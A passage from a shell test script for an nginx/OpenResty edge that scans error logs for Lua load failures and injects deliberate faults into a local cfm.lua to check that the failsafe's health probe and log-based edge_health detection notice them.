grep -hE "module '[^']+' not found|failed to load|error loading module|attempt to call|\[emerg\]|\[alert\]" \
    "$R"/logs/*.log "$R"/req/logs/error.log 2>/dev/null \
    | grep -vE 'resty\.openssl' \
    | grep -vE "$nofile_skip" | sort -u | head -20 >"$R/loaderr" || true
check "no Lua load errors in the edge's error logs" test ! -s "$R/loaderr"
[ -s "$R/loaderr" ] && sed 's/^/        /' "$R/loaderr"
echo "  (expected without a daemon:) $(cat "$R"/logs/*.log 2>/dev/null | grep -c 'connect() to unix:' || true) unix-socket connect failures"

# A cfm.lua that does not run is a 500 on every site that needs it, and CFM's DNAT failsafe takes the edge out of the way by what /__ssl_debug says. So the
# probe has to go through cfm.lua, also where cfm-edge takes the first steps itself and the node's own requests need no Lua (every node, since 2026-12-31).
# One that stops later, on a visitor's request, lets it pass without WAF and challenge: the probe does not hear of that, CFM's edge_health reads it in the log.
if [ "$NGX_CFM" = 1 ]; then
    echo '"~." on;' >"$R/conf/cfm-flow.conf"; echo '"~." on;' >"$R/conf/cfm-middle.conf"
    cp -p "$R/lib/lua/cfm.lua" "$R/cfm.lua.whole"
    # what the probe says on both ports with the cfm.lua that is there now; $1: what it should say, waited for
    probe_with() {
        local got=""
        "$BIN" -p "$R" -c "$R/conf/nginx.conf" -s reload; sleep 0.5
        for _ in $(seq 1 40); do got="$(dbg_both)"; [ "$got" != "$1" ] || break; sleep 0.25; done
        echo "$got"
    }
    well="$(probe_with "200 200")"
    echo 'error("a broken cfm.lua")' >"$R/lib/lua/cfm.lua"
    broken="$(probe_with "500 500")"
    check "the failsafe's probe hears of a cfm.lua that does not run: $broken, and with a whole one $well" test "$broken $well" = "500 500 200 200"
    sed 's/^local function main()$/local function main() error("a fault behind the first steps")/' "$R/cfm.lua.whole" >"$R/lib/lua/cfm.lua"
    later="$(probe_with "200 200")"
    curl -s -o /dev/null --max-time 5 --interface 127.0.0.77 -H 'CF-Connecting-IP: 203.0.113.9' -H 'Host: later.example.com' -d a=1 http://127.0.0.1:9080/ || true
    # the same words as in CFM's internal/apiserver/edge_health_lua.go
    at='^[0-9]{4}/[0-9]{2}/[0-9]{2} [0-9:]{8} \[error\] [0-9]+#[0-9]+: (\*[0-9]+ )?'
    check "one that stops on a visitor's request: not the probe's to hear ($later), the log says it as edge_health reads it" \
        bash -c 'test "$1" = "200 200" && grep -qE "$2"'"'"'\[lua\] ([^ ]+ ){1,2}\[cfm\] request_failure .* stack=([^ ]*/)?cfm[a-z_]*\.lua:[0-9]+: a fault behind'"'"' "$3"' _ "$later" "$at" "$R/logs/error.log"
    check "  and one that does not run" grep -qE "${at}(lua entry thread aborted: |failed to (load external Lua file|run access_by_lua)).*a broken cfm\.lua" "$R/logs/error.log"
    cat "$R/cfm.lua.whole" >"$R/lib/lua/cfm.lua"; rm -f "$R/cfm.lua.whole" "$R/conf/cfm-flow.conf" "$R/conf/cfm-middle.conf"
    probe_with "200 200" >/dev/null
fi

stop_all
asan_check || fail=1; ASAN_DIR=""   # the EXIT trap checks only what was not
if [ "$fail" = 0 ]; then echo "CFM CONF OK"; else echo "CFM CONF FAILED"; tail -40 "$R"/logs/error.log 2>/dev/null; exit 1; fi
